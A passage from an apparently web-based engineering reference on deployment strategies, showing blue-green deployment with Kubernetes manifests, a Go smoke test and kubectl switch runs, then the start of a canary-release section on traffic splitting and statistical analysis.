<p><strong>What doesn't move with the switch.</strong> Requests in flight finish where they started. Keep-alive HTTP connections, gRPC channels and <a href="#websockets">WebSockets</a> are bound to the pod or instance they were opened to, so they stay on blue until blue closes them. In-memory sessions stay on blue too. And green starts cold: empty caches, fresh connection pools, a JIT or lazy init that hasn't run. Warm it with the smoke tests or synthetic traffic before the switch (<a href="#cold-starts">cold starts</a>).</p>

<h3>Deployment strategies compared</h3>
<table>
  <tr><th>Strategy</th><th>Downtime</th><th>Rollback speed</th><th>Extra capacity</th><th>Users exposed to a bad release</th><th>Complexity</th></tr>
  <tr><td><strong>Recreate</strong> (stop all, start all)</td><td>yes, start-up time</td><td>another full redeploy</td><td>none</td><td>everyone, after an outage</td><td>lowest</td></tr>
  <tr><td><strong><a href="#rolling-deployments">Rolling</a></strong></td><td>none if probes and drain are right</td><td>a reverse rollout: minutes</td><td>a few surge pods</td><td>a growing share, then everyone</td><td>low (Kubernetes default)</td></tr>
  <tr><td><strong>Blue-green</strong></td><td>none</td><td>one switch: seconds</td><td>2× during the release</td><td>everyone at once, after a smoke test</td><td>medium: two stacks, a router, shared-DB discipline</td></tr>
  <tr><td><strong><a href="#canary-releases">Canary</a></strong></td><td>none</td><td>set weight to 0: seconds</td><td>small (the canary pods)</td><td>a small slice first (1–5%), then more</td><td>higher: traffic splitting + metric analysis</td></tr>
  <tr><td><strong>Shadow / dark launch</strong></td><td>none</td><td>nothing to undo: users never saw it</td><td>up to 2× (mirrored traffic)</td><td>no one: responses are discarded</td><td>highest: side effects of mirrored writes must be suppressed</td></tr>
</table>
<p>They combine. A common setup is blue-green for the infrastructure switch plus <a href="#feature-flags">feature flags</a> to release behaviour, or a canary step on the way to the full switch.</p>

<h2>Example</h2>
<p>On a kind cluster (Kubernetes in Docker), two Deployments run the same Go service image as the <a href="#rolling-deployments">rolling deployments</a> example (it answers <code>GET /</code> with its version): <code>shop-blue</code> with v1 and <code>shop-green</code> with v2. Green's manifest is identical except for <code>slot: green</code> and the image tag:</p>
<pre><code>apiVersion: apps/v1
kind: Deployment
metadata:
  name: shop-blue
spec:
  replicas: 2
  selector:
    matchLabels: {app: shop, slot: blue}
  template:
    metadata:
      labels: {app: shop, slot: blue}
    spec:
      containers:
        - name: web
          image: swe-cicd-d/app:v1
          imagePullPolicy: Never
          ports:
            - containerPort: 8080
          readinessProbe:
            httpGet: {path: /readyz, port: 8080}
            periodSeconds: 2
          lifecycle:
            preStop:
              sleep: {seconds: 5}</code></pre>
<p>Two Services: <code>shop</code> is what users call; <code>shop-preview</code> always points at the idle stack:</p>
<pre><code>apiVersion: v1
kind: Service
metadata:
  name: shop
spec:
  selector: {app: shop, slot: blue} # live: the switch is this one label
  ports:
    - port: 80
      targetPort: 8080
---
apiVersion: v1
kind: Service
metadata:
  name: shop-preview
spec:
  selector: {app: shop, slot: green} # idle stack, for smoke tests only
  ports:
    - port: 80
      targetPort: 8080</code></pre>
<p>The gate before the switch is a small Go smoke test that runs inside the cluster against the preview Service. It fails the release if any request errors, reports the wrong version, or is slower than a budget:</p>
<pre><code>func main() {
	url := flag.String("url", "http://web-preview/", "the idle stack, not the live one")
	want := flag.String("want", "", "version the idle stack must report")
	n := flag.Int("n", 50, "requests to send")
	maxLat := flag.Duration("max", 300*time.Millisecond, "slowest acceptable response")
	flag.Parse()

	client := &amp;http.Client{Timeout: 2 * time.Second}
	var fails []string
	var slowest time.Duration
	for i := range *n {
		start := time.Now()
		resp, err := client.Get(*url)
		if err != nil {
			fails = append(fails, err.Error())
			continue
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		lat := time.Since(start)
		slowest = max(slowest, lat)
		got := strings.TrimSpace(string(body))
		switch {
		case resp.StatusCode != http.StatusOK:
			fails = append(fails, fmt.Sprintf("req %d: HTTP %d", i, resp.StatusCode))
		case got != *want:
			fails = append(fails, fmt.Sprintf("req %d: version %q, want %q", i, got, *want))
		case lat &gt; *maxLat:
			fails = append(fails, fmt.Sprintf("req %d: %v &gt; %v", i, lat.Round(time.Millisecond), *maxLat))
		}
	}
	if len(fails) &gt; 0 {
		fmt.Printf("smoke FAILED: %d/%d bad, first: %s&#92;n", len(fails), *n, fails[0])
		os.Exit(1)
	}
	fmt.Printf("smoke ok: %d/%d answered %s, slowest %v&#92;n", *n, *n, *want, slowest.Round(time.Millisecond))
}</code></pre>
<p>Two Go load clients run in the cluster at 50 requests per second each. Client 1 opens a new connection per request; client 2 reuses keep-alive connections, as most real HTTP clients and proxies do. We smoke-test green, switch to it, and switch back:</p>
<pre><code># laptop run: kind cluster, 2 blue pods (v1) + 2 green pods (v2); two Go load clients
# at 50 req/s each, started at t=0 (one new connection per request, one keep-alive)
t=3s $ kubectl run smoke --image=swe-cicd-d/smoke:1 -- -url http://shop-preview/ -want v2
smoke ok: 50/50 answered v2, slowest 57ms
t=14s $ kubectl patch svc shop -p '{"spec":{"selector":{"slot":"green"}}}'
service/shop patched
t=26s $ kubectl patch svc shop -p '{"spec":{"selector":{"slot":"blue"}}}'
service/shop patched

# client 1: new connection per request
t=12s v1=50
t=13s v1=49
t=14s v1=1 v2=49
t=15s v2=50
t=16s v2=50
…
t=24s v2=50
t=25s v2=50
t=26s v1=43 v2=7
t=27s v1=49
t=28s v1=50
…
total: v1=1388 v2=604     (no errors)

# client 2: keep-alive, same 40 s
t=12s v1=50
t=13s v1=49
t=14s v1=50
t=15s v1=50
t=16s v1=50
…
total: v1=1992           (never saw green)</code></pre>
<figure class="diagram">
<svg viewBox="0 0 780 260" role="img" aria-label="Which version answered, second by second: the new-connection client flips to green at second 14 and back to blue at second 26; the keep-alive client stays on blue the whole time; in a second run the keep-alive client moves to green only when blue is scaled down and drains, around second 17.">
  <defs><marker id="arr-bg-3" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="170" y="24" class="small">each cell = 1 second of answers: plain = mostly v1 (blue stack), green = mostly v2</text>
  <path class="line bad dashed" d="M380 64 V136"/>
  <text x="380" y="58" text-anchor="middle" class="small">switch to green</text>
  <path class="line bad dashed" d="M560 64 V136"/>
  <text x="560" y="58" text-anchor="middle" class="small">switch back</text>
  <text x="160" y="85" text-anchor="end" class="small">new conn per request</text>
  <rect class="box" x="170" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="185" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="200" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="215" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="230" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="245" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="260" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="275" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="290" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="305" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="320" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="335" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="350" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="365" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="380" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="395" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="410" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="425" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="440" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="455" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="470" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="485" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="500" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="515" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="530" y="70" width="14" height="22" rx="2"/>
  <rect class="box ok" x="545" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="560" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="575" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="590" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="605" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="620" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="635" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="650" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="665" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="680" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="695" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="710" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="725" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="740" y="70" width="14" height="22" rx="2"/>
  <rect class="box" x="755" y="70" width="14" height="22" rx="2"/>
  <text x="160" y="125" text-anchor="end" class="small">keep-alive client</text>
  <rect class="box" x="170" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="185" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="200" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="215" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="230" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="245" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="260" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="275" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="290" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="305" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="320" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="335" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="350" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="365" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="380" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="395" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="410" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="425" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="440" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="455" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="470" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="485" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="500" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="515" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="530" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="545" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="560" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="575" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="590" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="605" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="620" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="635" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="650" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="665" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="680" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="695" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="710" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="725" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="740" y="110" width="14" height="22" rx="2"/>
  <rect class="box" x="755" y="110" width="14" height="22" rx="2"/>
  <text x="160" y="205" text-anchor="end" class="small">keep-alive, run 2</text>
  <rect class="box" x="170" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="185" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="200" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="215" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="230" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="245" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="260" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="275" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="290" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="305" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="320" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="335" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="350" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="365" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="380" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="395" y="190" width="14" height="22" rx="2"/>
  <rect class="box" x="410" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="425" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="440" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="455" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="470" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="485" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="500" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="515" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="530" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="545" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="560" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="575" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="590" y="190" width="14" height="22" rx="2"/>
  <rect class="box ok" x="605" y="190" width="14" height="22" rx="2"/>
  <path class="line" d="M170 150 H770"/>
  <text x="170" y="166" text-anchor="middle" class="small">0 s</text>
  <text x="470" y="166" text-anchor="middle" class="small">20 s</text>
  <text x="765" y="166" text-anchor="middle" class="small">40 s</text>
  <path class="line bad dashed" d="M230 182 V218"/>
  <text x="236" y="236" class="small">switch</text>
  <path class="line bad dashed" d="M350 182 V218"/>
  <text x="356" y="236" class="small">blue scaled to 0 (preStop 5 s, then drain)</text>
</svg>
<figcaption>Real per-second results from the runs above and below. Mixed seconds (14 and 26 for client 1, 17 in run 2) are drawn by majority.</figcaption>
</figure>
<p>Client 1 flipped from v1 to v2 within one second of the patch, and back within one second of the second patch, with zero errors: 1,992 requests, all answered. Client 2 <strong>never saw green</strong>: its pooled connections were opened to blue pods, and a selector change only affects new connections. Run 2 shows when such clients do move: when blue is drained.</p>
<pre><code># run 2: keep-alive client only; switch at t=4 s, then scale blue to 0 at t=12 s
$ kubectl patch svc shop -p '{"spec":{"selector":{"slot":"green"}}}'
$ kubectl scale deploy/shop-blue --replicas=0
t=12s v1=50
t=13s v1=50
t=14s v1=49
t=15s v1=48
t=16s v1=45
t=17s v1=11 v2=39
t=18s v2=45
t=19s v2=50
…
total: v1=850 v2=634     (no errors)</code></pre>
<p>Five seconds after the scale-down (the preStop sleep), the blue pods received SIGTERM, Go's <code>Shutdown</code> closed the idle keep-alive connections, and the client reconnected to green, again without a single error. If blue had been killed abruptly instead, those pooled connections would have failed.</p>

<p><strong>Real-world scenario (hypothetical).</strong> A checkout service runs 20 instances behind an ALB. Release day: 20 green instances start, warm their caches from a synthetic replay for 10 minutes, pass smoke tests, and the listener is switched. Four minutes later the payment error rate goes from 0.2% to 3%. The on-call engineer switches the listener back: errors drop within seconds, because 20 warm blue instances were still there. The cost: 40 instances for about an hour per release. The catch found in the postmortem: green had already written 1,200 orders with a new optional field; blue ignored it safely only because the column was added in the release before (expand first).</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>Migrations that break blue.</strong> Dropping or renaming a column in the green release makes the switch back fail. Every schema change must be compatible with both versions; contract in a later release.</li>
  <li><strong>Stateful sessions and long-lived connections.</strong> In-memory sessions are lost at the switch, and pooled connections stay on blue (our keep-alive client never moved). Keep sessions in a shared store; make servers close idle connections on drain; give WebSocket clients a reconnect path.</li>
  <li><strong>Forgetting to drain blue, or killing it too early.</strong> Blue left running forever doubles cost and serves stale traffic to old connections; blue killed at once breaks those connections and removes your instant rollback. Drain gracefully, after a watch period.</li>
  <li><strong>DNS-based switching.</strong> Caches ignore your urgency: the switch (and the switch back) takes TTL plus client caching, never one step. Prefer a load balancer or Service switch.</li>
  <li><strong>A cold green.</strong> The first minutes after the switch are the slowest: empty caches and new connection pools. Warm up before the switch, and compare green's latency against blue's, not against zero.</li>
  <li><strong>Drift between stacks.</strong> If green is rebuilt by hand, it differs from blue in config, size or network rules. Create both from the same code (<a href="#infrastructure-as-code">infrastructure as code</a>) and smoke-test the real thing.</li>
</ul>
<div class="callout warn"><strong>The switch back is only instant while blue is intact.</strong> Once blue is scaled down, or green has written data blue can't read, "rollback" becomes a redeploy or a data fix (<a href="#rollbacks">rollbacks</a>).</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>Two full stacks; deploy and test the idle one, then switch all traffic at the router in one step. Rollback is the same switch in reverse.</li>
  <li>The database is shared, so every release must work with the schema of the other colour: expand, switch, contract later.</li>
  <li>A switch moves new connections only. Our keep-alive client stayed on blue until blue drained; plan drains and reconnects.</li>
  <li>The price is 2× capacity during the release, plus warm-up and drift risk; DNS switches are slow and fuzzy.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#rolling-deployments">Rolling Deployments</a> · <a href="#canary-releases">Canary Releases</a> · <a href="#rollbacks">Rollbacks</a> · <a href="#database-migrations">Database Migrations</a> · <a href="#load-balancing">Load Balancing</a> · <a href="#feature-flags">Feature Flags</a></p>
`;
CONTENT["canary-releases"] = `
<p class="tldr"><strong>TL;DR</strong>: A canary release sends a small share of real traffic (say 1–5%) to the new version, compares it with the old version running <em>at the same time</em>, and only then widens the share in steps up to 100%. If the canary looks worse, traffic goes back to the old version in seconds. Like the canary in a coal mine, a few users meet the danger first, so the rest of the users never do.</p>

<h2>The problem it solves</h2>
<p>Tests and staging catch a lot, but real traffic has data, clients and load no test suite has: a query plan that is slow on the real table, a client that sends a field you forgot, a leak that needs an hour of traffic. Ship to everyone and every user hits that bug at once.</p>
<p>A canary limits the <strong>blast radius</strong> to the share you chose and the <strong>time</strong> a bad release runs, and it turns "is this release OK?" into a measurement.</p>
<p>A <a href="#rolling-deployments">rolling update</a> moves on as soon as pods pass readiness, and <a href="#blue-green-deployment">blue-green</a> switches 100% at once. A canary deliberately holds at a small share and <em>waits for evidence</em>.</p>

<h2>How it works</h2>
<figure class="diagram">
<svg viewBox="0 0 780 360" role="img" aria-label="Users send requests with a user id to a router. The router hashes release and user id, and sends 95 percent of users to the stable v1 pool and 5 percent to the canary v2 pool. Both pools report metrics per version to an analyser that compares the canary with the baseline: errors, latency percentiles and saturation. The analyser's verdict goes to a controller. On pass the controller sets the next weight on the router; on fail it sets the weight to 0.">
  <defs><marker id="arr-can-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="20" y="140" width="120" height="60" rx="8"/><text x="80" y="166" text-anchor="middle" class="title">users</text><text x="80" y="184" text-anchor="middle" class="small">X-User: id</text>
  <path class="line" d="M140 170 H188" marker-end="url(#arr-can-1)"/>
  <rect class="box accent" x="190" y="116" width="170" height="108" rx="8"/><text x="275" y="142" text-anchor="middle" class="title">router</text><text x="275" y="164" text-anchor="middle" class="small">hash(release + user)</text><text x="275" y="180" text-anchor="middle" class="small">% 100 &lt; weight ?</text><text x="275" y="204" text-anchor="middle" class="small">weight = 5</text>
  <rect class="box" x="440" y="36" width="170" height="70" rx="8"/><text x="525" y="64" text-anchor="middle" class="title">stable v1</text><text x="525" y="84" text-anchor="middle" class="small">95% of users (baseline)</text>
  <rect class="box accent" x="440" y="232" width="170" height="70" rx="8"/><text x="525" y="260" text-anchor="middle" class="title">canary v2</text><text x="525" y="280" text-anchor="middle" class="small">5% of users</text>
  <path class="line" d="M360 140 L438 80" marker-end="url(#arr-can-1)"/><text x="384" y="96" text-anchor="middle" class="small">no</text>
  <path class="line accent" d="M360 200 L438 262" marker-end="url(#arr-can-1)"/><text x="384" y="250" text-anchor="middle" class="small">yes</text>
  <rect class="box" x="640" y="116" width="128" height="108" rx="8"/><text x="704" y="142" text-anchor="middle" class="title">analyser</text><text x="704" y="164" text-anchor="middle" class="small">canary vs baseline</text><text x="704" y="180" text-anchor="middle" class="small">errors, p99,</text><text x="704" y="196" text-anchor="middle" class="small">saturation</text>
  <path class="line dashed" d="M610 80 L690 114" marker-end="url(#arr-can-1)"/>
  <path class="line dashed" d="M610 262 L690 226" marker-end="url(#arr-can-1)"/>
  <text x="694" y="66" text-anchor="middle" class="small">metrics by version</text>
  <rect class="box" x="190" y="262" width="170" height="52" rx="8"/><text x="275" y="284" text-anchor="middle" class="title">controller</text><text x="275" y="302" text-anchor="middle" class="small">step plan + verdicts</text>
  <path class="line" d="M704 224 V336 H275 V316" marker-end="url(#arr-can-1)"/>
  <text x="490" y="330" text-anchor="middle" class="small">verdict: pass / fail / need more data</text>
  <path class="line accent" d="M275 262 V226" marker-end="url(#arr-can-1)"/>
  <text x="170" y="248" text-anchor="end" class="small">set weight:</text>
  <text x="170" y="264" text-anchor="end" class="small">next step or 0</text>
</svg>
<figcaption>Router, analyser and controller form a loop. Nothing in it is specific to Kubernetes: a load balancer, a mesh or your own Go proxy can play the router.</figcaption>
</figure>
<ol>
  <li><strong>Two versions side by side</strong>, sharing the same database, queues and caches, so both must be compatible with them (<a href="#database-migrations">database migrations</a>).</li>
  <li><strong>A traffic split</strong> you can change in seconds (below).</li>
  <li><strong>An analysis</strong> against a <strong>baseline</strong>: the old version over the same minutes, with the same traffic mix and downstream health. "Last week" mixes the release's effect with everything else that changed.</li>
  <li><strong>A step plan and an automatic decision</strong>: pass → next weight, fail → weight 0, too little data → wait.</li>
</ol>

<h3>Splitting the traffic</h3>
<figure class="diagram">
<svg viewBox="0 0 780 224" role="img" aria-label="Three ways to split traffic. One: replica ratio, a Service spreads connections over 9 v1 pods and 1 v2 pod, so the canary gets about 10 percent and the step size is limited by the replica count. Two: weighted routing, a load balancer, mesh or Gateway API route sends 95 percent to the v1 Service and 5 percent to v2, independent of replica counts. Three: header or cohort routing, a rule sends staff or requests with a canary header to v2 and everyone else to v1.">
  <defs><marker id="arr-can-3" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="130" y="22" text-anchor="middle" class="title">1. replica ratio</text>
  <rect class="box" x="75" y="36" width="110" height="36" rx="8"/><text x="130" y="59" text-anchor="middle">Service</text>
  <rect class="box" x="18" y="122" width="130" height="44" rx="8"/><text x="83" y="149" text-anchor="middle">v1 × 9 pods</text>
  <rect class="box accent" x="158" y="122" width="84" height="44" rx="8"/><text x="200" y="149" text-anchor="middle">v2 × 1</text>
  <path class="line" d="M120 72 L83 120" marker-end="url(#arr-can-3)"/>
  <path class="line accent" d="M140 72 L200 120" marker-end="url(#arr-can-3)"/>
  <text x="77" y="104" text-anchor="end" class="small">~90%</text>
  <text x="206" y="104" class="small">~10%</text>
  <text x="130" y="192" text-anchor="middle" class="small">10% = 1 of 10 pods, random</text>
  <text x="130" y="208" text-anchor="middle" class="small">step size limited by replicas</text>
  <text x="390" y="22" text-anchor="middle" class="title">2. weighted route</text>
  <rect class="box" x="315" y="36" width="150" height="36" rx="8"/><text x="390" y="59" text-anchor="middle">LB / mesh / route</text>
  <rect class="box" x="278" y="122" width="104" height="44" rx="8"/><text x="330" y="149" text-anchor="middle">v1 Service</text>
  <rect class="box accent" x="398" y="122" width="104" height="44" rx="8"/><text x="450" y="149" text-anchor="middle">v2 Service</text>
  <path class="line" d="M380 72 L330 120" marker-end="url(#arr-can-3)"/>
  <path class="line accent" d="M400 72 L450 120" marker-end="url(#arr-can-3)"/>
  <text x="324" y="104" text-anchor="end" class="small">weight 95</text>
  <text x="456" y="104" class="small">weight 5</text>
  <text x="390" y="192" text-anchor="middle" class="small">any %, any replica count</text>
  <text x="390" y="208" text-anchor="middle" class="small">Gateway API, Istio, ALB, NGINX</text>
  <text x="650" y="22" text-anchor="middle" class="title">3. header / cohort</text>
  <rect class="box" x="590" y="36" width="120" height="36" rx="8"/><text x="650" y="59" text-anchor="middle">routing rule</text>
  <rect class="box" x="538" y="122" width="104" height="44" rx="8"/><text x="590" y="149" text-anchor="middle">everyone else</text>
  <rect class="box accent" x="658" y="122" width="104" height="44" rx="8"/><text x="710" y="149" text-anchor="middle">staff, beta</text>
  <path class="line" d="M640 72 L590 120" marker-end="url(#arr-can-3)"/>
  <path class="line accent" d="M660 72 L710 120" marker-end="url(#arr-can-3)"/>
  <text x="584" y="104" text-anchor="end" class="small">default</text>
  <text x="716" y="104" class="small">header</text>
  <text x="650" y="192" text-anchor="middle" class="small">chosen users, not random</text>
  <text x="650" y="208" text-anchor="middle" class="small">good first step, biased sample</text>
  <path class="line dashed" d="M262 14 V214" style="stroke: var(--line)"/>
  <path class="line dashed" d="M522 14 V214" style="stroke: var(--line)"/>
</svg>
<figcaption>Replica ratio is free but coarse. Weights decouple traffic share from pod count. Cohorts are not random, so they test "does it work for staff", not "is it as good as v1".</figcaption>
</figure>
<ul>
  <li><strong>Replica ratio.</strong> Two Deployments share a label behind one Service: 9 pods of v1 and 1 of v2 give the canary about 10% of connections. No extra software, but 1% needs 100 pods, and long-lived keep-alive or gRPC connections make the split lumpy. Argo Rollouts falls back to this without a traffic router (10% on 10 replicas = 1 canary pod, 9 stable).</li>
  <li><strong>Weighted routing.</strong> The router owns the split. In the Kubernetes Gateway API, <code>backendRefs</code> in an <code>HTTPRoute</code> rule take a <code>weight</code>; the docs call it "a proportional split of traffic (rather than percentage)": weights 90 and 10 send 90% / 10%, and a missing weight defaults to 1. Meshes and cloud load balancers work the same way.</li>
  <li><strong>Header or cohort.</strong> Route staff or beta users by header, cookie or attribute. A good first look, but a biased sample.</li>
</ul>
<p>Whichever you use, make the split <strong>sticky per user</strong>: hash a stable id, as the example does, so a user doesn't bounce between versions on every request (two UIs, two cache formats). Salt the hash with the release id, or the same 1% of users becomes the test group for every release.</p>

<h3>The analysis</h3>
<p>Pick a few metrics the change could break: <strong>error rate</strong>, <strong>latency percentiles</strong> (<a href="#p99-latency">p99</a>, not averages) and <strong>saturation</strong> (memory, goroutines, pool usage: leaks show here first). Google's SRE Workbook chapter on canarying advises "perhaps no more than a dozen" and warns that CPU can make the process noisy.</p>
<p>Why per version? The Workbook's example: a canary with a 20% error rate on 5% of traffic shows up as a <strong>1% error rate for the whole service</strong>, which "might be indistinguishable from other sources of errors". So <a href="#metrics">metrics</a> need a <code>version</code> label. Keep absolute limits from your <a href="#slos">SLOs</a> too: if both versions fail because a shared dependency is down, "canary = baseline" is no reason to promote, and the canary's errors still spend <a href="#error-budgets">error budget</a>.</p>
<p><strong>The statistics problem.</strong> At 1% of a small service the canary may see a few dozen requests per interval. One unlucky error in 50 is 2%, "four times the baseline", and pure noise; a real 4% error rate can show as 0 errors in 20 requests. A judge needs a <strong>minimum sample</strong> before it passes and a <strong>significance test</strong> before it fails. The example uses a two-proportion z-test. Kayenta, the canary judge that Netflix and Google released for Spinnaker in 2018, classifies each metric with a Mann-Whitney U test, a test that makes no assumption about the distribution's shape.</p>

<h3>Tools</h3>
<ul>
  <li><strong>Argo Rollouts</strong> (CNCF Argo project): a <code>Rollout</code> replaces the Deployment, with canary steps such as <code>setWeight: 5</code> and <code>pause: {duration: 10m}</code> (no duration = wait for <code>kubectl argo rollouts promote</code>). A failed <code>AnalysisTemplate</code> (e.g. a Prometheus query) aborts the rollout.</li>
  <li><strong>Flagger</strong>: "a Cloud Native Computing Foundation graduated project and part of Flux family". It watches a normal Deployment, creates the canary, and shifts weight while metric checks pass, via the Gateway API, Istio, Linkerd, NGINX and others.</li>
  <li><strong>Spinnaker + Kayenta</strong>: a canary stage in Spinnaker pipelines with statistical judgement (multi-cloud, VMs as well as Kubernetes).</li>
</ul>

<h3>The step plan</h3>
<figure class="diagram">
<svg viewBox="0 0 780 300" role="img" aria-label="A hypothetical step plan over 45 minutes. The canary weight rises as a staircase: 1 percent for the first 10 minutes to catch crashes, 5 percent until minute 20 for the first real statistics, 25 percent until minute 30 to check p99 and saturation, 50 percent until minute 40 as a last check, then 100 percent. A red dashed branch shows a failed check at minute 14 during the 5 percent step, dropping the weight to 0.">
  <defs><marker id="arr-can-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <path class="line" d="M80 250 H740"/>
  <path class="line" d="M80 250 V30"/>
  <path class="line" d="M75 250 H80"/><text x="70" y="254" text-anchor="end" class="small">0%</text>
  <path class="line" d="M75 197.5 H80"/><text x="70" y="201" text-anchor="end" class="small">25%</text>
  <path class="line" d="M75 145 H80"/><text x="70" y="149" text-anchor="end" class="small">50%</text>
  <path class="line" d="M75 40 H80"/><text x="70" y="44" text-anchor="end" class="small">100%</text>
  <path class="line" d="M80 250 V255"/><text x="80" y="268" text-anchor="middle" class="small">0</text>
  <path class="line" d="M230 250 V255"/><text x="230" y="268" text-anchor="middle" class="small">10</text>
  <path class="line" d="M380 250 V255"/><text x="380" y="268" text-anchor="middle" class="small">20</text>
  <path class="line" d="M530 250 V255"/><text x="530" y="268" text-anchor="middle" class="small">30</text>
  <path class="line" d="M680 250 V255"/><text x="680" y="268" text-anchor="middle" class="small">40 min</text>
  <path class="line dashed" d="M230 40 V250" style="stroke: var(--line)"/>
  <path class="line dashed" d="M380 40 V250" style="stroke: var(--line)"/>
  <path class="line dashed" d="M530 40 V250" style="stroke: var(--line)"/>
